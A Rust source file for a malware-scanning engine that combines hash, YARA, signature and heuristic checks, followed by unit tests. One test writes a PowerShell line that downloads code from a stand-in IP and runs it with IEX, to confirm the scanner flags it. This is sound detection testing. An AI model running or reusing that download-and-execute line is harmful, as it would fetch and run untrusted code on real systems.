//! The detection engine: runs hash, YARA, signature and heuristic checks on
//! one file and turns the results into a single [`Finding`].

use crate::hashdb::HashDb;
use crate::hashing::sha256_bytes;
use crate::heuristics::{self, Origin};
use crate::model::{Category, Detection, Finding, Severity};
use crate::paths;
use crate::rules::{self, RuleSet};
use crate::signature::{self, SignatureStatus};
use std::fs::File;
use std::io::Read;
use std::path::Path;
use std::time::Duration;

/// Files above this size are skipped (large files are almost never malware
/// droppers, and reading them would slow scans down a lot).
pub const DEFAULT_MAX_FILE_SIZE: u64 = 100 * 1024 * 1024;

pub struct Engine {
    pub hashes: HashDb,
    pub rules: RuleSet,
    pub max_file_size: u64,
}

/// What happened to one file.
#[derive(Debug, Default)]
pub struct FileOutcome {
    pub finding: Option<Finding>,
    pub bytes: u64,
    /// Deep checks were skipped because a trusted publisher signed the file.
    pub skipped_signed: bool,
    /// The file was not of a type worth scanning.
    pub not_interesting: bool,
    pub error: bool,
}

impl Engine {
    /// Load the downloaded signatures if present; otherwise use the built-in ones.
    pub fn load() -> Self {
        let dir = paths::signatures_dir();
        let mut hashes = HashDb::builtin();
        if let Ok(db) = HashDb::load(&dir.join("hashes.db")) {
            hashes.merge(&db);
        }
        let rules = RuleSet::load(&dir.join("rules.db")).unwrap_or_else(|_| RuleSet::builtin());
        Engine {
            hashes,
            rules,
            max_file_size: DEFAULT_MAX_FILE_SIZE,
        }
    }

    /// Built-in signatures only (used by tests and as a fallback).
    pub fn builtin() -> Self {
        Engine {
            hashes: HashDb::builtin(),
            rules: RuleSet::builtin(),
            max_file_size: DEFAULT_MAX_FILE_SIZE,
        }
    }

    pub fn new_scanner(&self) -> yara_x::Scanner<'_> {
        let mut s = yara_x::Scanner::new(&self.rules.rules);
        s.set_timeout(Duration::from_secs(15));
        s
    }

    /// Run YARA over bytes; returns (severity, rule name, description) per match.
    pub fn yara_matches(&self, scanner: &mut yara_x::Scanner, data: &[u8]) -> Vec<crate::memory::RuleHit> {
        let Ok(results) = scanner.scan(data) else {
            return Vec::new();
        };
        results
            .matching_rules()
            .filter(|r| !rules::is_noisy(r.identifier()))
            .map(|r| {
                let desc = rules::description(&r).unwrap_or_else(|| "Matched a malware detection rule".into());
                (rules::classify(&r), r.identifier().to_string(), desc)
            })
            .collect()
    }

    /// Scan one file.
    pub fn scan_file(&self, scanner: &mut yara_x::Scanner, path: &Path, origin: Origin) -> FileOutcome {
        let mut out = FileOutcome::default();
        let Ok(meta) = std::fs::metadata(path) else {
            out.error = true;
            return out;
        };
        if !meta.is_file() || meta.len() == 0 || meta.len() > self.max_file_size {
            out.not_interesting = true;
            return out;
        }
        let Ok(mut file) = File::open(path) else {
            out.error = true;
            return out;
        };
        let mut head = [0u8; 2];
        let n = file.read(&mut head).unwrap_or(0);
        // Files found while walking folders are only scanned if they could run
        // code. Anything a startup entry or running process points at is
        // always scanned.
        if origin == Origin::File && !heuristics::is_interesting(path, &head[..n]) {
            out.not_interesting = true;
            return out;
        }
        let mut data = Vec::with_capacity(meta.len() as usize);
        data.extend_from_slice(&head[..n]);
        if file.read_to_end(&mut data).is_err() {
            out.error = true;
            return out;
        }
        out.bytes = data.len() as u64;

        let category = match origin {
            Origin::File => Category::File,
            Origin::Running => Category::Process,
            Origin::Startup => Category::Startup,
        };
        let sha = sha256_bytes(&data);
        let mut finding: Option<Finding> = None;
        let mut add = |sev: Severity, name: String, detail: String, det: Detection| {
            let f = finding.get_or_insert_with(|| {
                let mut f = Finding::new(sev, category, name.clone());
                f.path = Some(path.to_path_buf());
                f.sha256 = Some(hex::encode(sha));
                f
            });
            // Prefer the more serious detection's name; for equal severity,
            // a named rule is more informative than a bare hash match.
            let named_rule = matches!(det, Detection::Yara { .. });
            if sev > f.severity || (sev == f.severity && named_rule && f.name == "Malware.KnownHash") {
                f.severity = sev;
                f.name = name;
            }
            if !f.details.contains(&detail) {
                f.details.push(detail);
            }
            f.detections.push(det);
        };

        if self.hashes.contains(&sha) {
            add(
                Severity::Malware,
                "Malware.KnownHash".into(),
                "File matches the fingerprint of a known malware sample".into(),
                Detection::Hash,
            );
        }

        let sig = if data.starts_with(b"MZ") {
            signature::verify(path)
        } else {
            SignatureStatus::Unknown
        };
        if signature::is_trusted_publisher(&sig) {
            out.skipped_signed = true;
        } else {
            for (sev, rule, desc) in self.yara_matches(scanner, &data) {
                // A valid signature from any publisher makes a pattern match
                // much less certain, so it's reported but not as Malware.
                // Known-malware hashes above still count as Malware.
                let (sev, desc) = match sig.signer() {
                    Some(signer) if sev == Severity::Malware => (
                        Severity::Suspicious,
                        format!("{desc} (but the file is validly signed by {signer})"),
                    ),
                    _ => (sev, desc),
                };
                add(sev, rule.clone(), desc, Detection::Yara { rule });
            }
            for h in heuristics::analyze(path, &data, &sig, origin) {
                let name = format!("Suspicious.{}", camel(h.check));
                add(
                    h.severity,
                    name,
                    h.detail,
                    Detection::Heuristic {
                        check: h.check.to_string(),
                    },
                );
            }
        }
        out.finding = finding;
        out
    }
}

/// `double-extension` -> `DoubleExtension`
fn camel(s: &str) -> String {
    s.split('-')
        .map(|w| {
            let mut c = w.chars();
            c.next()
                .map(|f| f.to_ascii_uppercase().to_string() + c.as_str())
                .unwrap_or_default()
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    use crate::testutil::write_eicar;

    #[test]
    fn detects_eicar_by_hash_and_rule() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("eicar.com");
        if !write_eicar(&p) {
            return;
        }
        let engine = Engine::builtin();
        let mut scanner = engine.new_scanner();
        let out = engine.scan_file(&mut scanner, &p, Origin::File);
        let f = out.finding.expect("EICAR must be detected");
        assert_eq!(f.severity, Severity::Malware);
        assert_eq!(f.name, "Warden_EICAR_Test_File");
        assert!(f.detections.contains(&Detection::Hash));
        assert!(f
            .detections
            .iter()
            .any(|d| matches!(d, Detection::Yara { rule } if rule == "Warden_EICAR_Test_File")));
    }

    #[test]
    fn clean_and_uninteresting_files() {
        let dir = tempfile::tempdir().unwrap();
        let txt = dir.path().join("notes.txt");
        std::fs::write(&txt, "hello").unwrap();
        let ps1 = dir.path().join("tidy.ps1");
        std::fs::write(&ps1, "Get-ChildItem $env:TEMP | Remove-Item -Recurse").unwrap();
        let engine = Engine::builtin();
        let mut scanner = engine.new_scanner();
        assert!(engine.scan_file(&mut scanner, &txt, Origin::File).not_interesting);
        let out = engine.scan_file(&mut scanner, &ps1, Origin::File);
        assert!(!out.not_interesting);
        assert!(out.finding.is_none());
    }

    #[test]
    fn suspicious_script_is_flagged_not_malware() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("update.ps1");
        std::fs::write(
            &p,
            "$w = New-Object Net.WebClient; IEX ($w.DownloadString('http://198.51.100.7/p'))",
        )
        .unwrap();
        let engine = Engine::builtin();
        let mut scanner = engine.new_scanner();
        let f = engine.scan_file(&mut scanner, &p, Origin::File).finding.unwrap();
        assert_eq!(f.severity, Severity::Suspicious);
        assert!(f.detections.iter().any(|d| matches!(d, Detection::Yara { .. })));
    }

    #[test]
    fn camel_case() {
        assert_eq!(camel("double-extension"), "DoubleExtension");
    }
}
